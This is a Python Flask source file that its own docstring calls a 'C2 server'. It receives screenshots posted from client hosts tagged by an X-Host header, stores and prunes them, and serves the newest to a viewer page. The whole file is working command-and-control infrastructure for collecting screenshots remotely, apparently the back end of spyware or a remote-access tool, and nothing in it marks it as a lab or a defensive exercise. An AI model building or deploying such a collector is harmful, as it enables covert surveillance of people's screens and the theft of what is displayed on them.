"""
C2 server: accepts screenshots, exposes the newest one, serves the viewer.

Routes
  POST /receive          raw PNG body -> stored in screenshots/
  GET  /latest           JSON metadata for the newest screenshot
  GET  /shots/<name>     the image itself, never cached
  GET  /                 viewer page
  GET  /health           liveness probe
"""

from __future__ import annotations

import os
import re
import time

from flask import Flask, jsonify, render_template, request, send_from_directory

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
UPLOAD_DIR = os.path.join(BASE_DIR, "screenshots")
KEEP_FILES = 300
os.makedirs(UPLOAD_DIR, exist_ok=True)

app = Flask(__name__)
app.config["MAX_CONTENT_LENGTH"] = 64 * 1024 * 1024

_SAFE = re.compile(r"[^A-Za-z0-9._-]+")


def _host_tag() -> str:
    raw = request.headers.get("X-Host", "unknown")
    return _SAFE.sub("-", raw).strip("-")[:40] or "unknown"


def _no_store(response):
    response.headers["Cache-Control"] = "no-store, max-age=0"
    response.headers["Pragma"] = "no-cache"
    return response


def _prune() -> None:
    with os.scandir(UPLOAD_DIR) as entries:
        names = sorted(
            (e.name for e in entries if e.name.endswith(".png")),
            key=lambda n: os.path.getmtime(os.path.join(UPLOAD_DIR, n)),
            reverse=True,
        )
    for stale in names[KEEP_FILES:]:
        try:
            os.remove(os.path.join(UPLOAD_DIR, stale))
        except OSError:
            pass


def _newest() -> str | None:
    newest_name, newest_mtime = None, -1.0
    with os.scandir(UPLOAD_DIR) as entries:
        for entry in entries:
            if not entry.name.endswith(".png"):
                continue
            mtime = entry.stat().st_mtime
            if mtime > newest_mtime:
                newest_name, newest_mtime = entry.name, mtime
    return newest_name


@app.route("/receive", methods=["POST"])
def receive() -> tuple[str, int]:
    payload = request.get_data()
    if not payload:
        return "No data", 400

    filename = f"{time.time_ns()}_{_host_tag()}.png"
    target = os.path.join(UPLOAD_DIR, filename)

    with open(target, "wb") as handle:
        handle.write(payload)

    app.logger.info("stored %s (%d bytes)", filename, len(payload))
    _prune()
    return "OK", 200


@app.route("/latest")
def latest():
    filename = _newest()
    if filename is None:
        return _no_store(jsonify({"filename": None}))

    path = os.path.join(UPLOAD_DIR, filename)
    return _no_store(jsonify({
        "filename": filename,
        "bytes": os.path.getsize(path),
        "received_at": int(os.path.getmtime(path)),
    }))


@app.route("/shots/<path:filename>")
def shots(filename: str):
    return _no_store(send_from_directory(UPLOAD_DIR, filename, conditional=False))


@app.route("/health")
def health():
    return _no_store(jsonify({"status": "ok", "files": len(os.listdir(UPLOAD_DIR))}))


@app.route("/")
def index():
    return _no_store(app.make_response(render_template("index.html")))


if __name__ == "__main__":
    app.run(host="127.0.0.1", port=5000, threaded=True)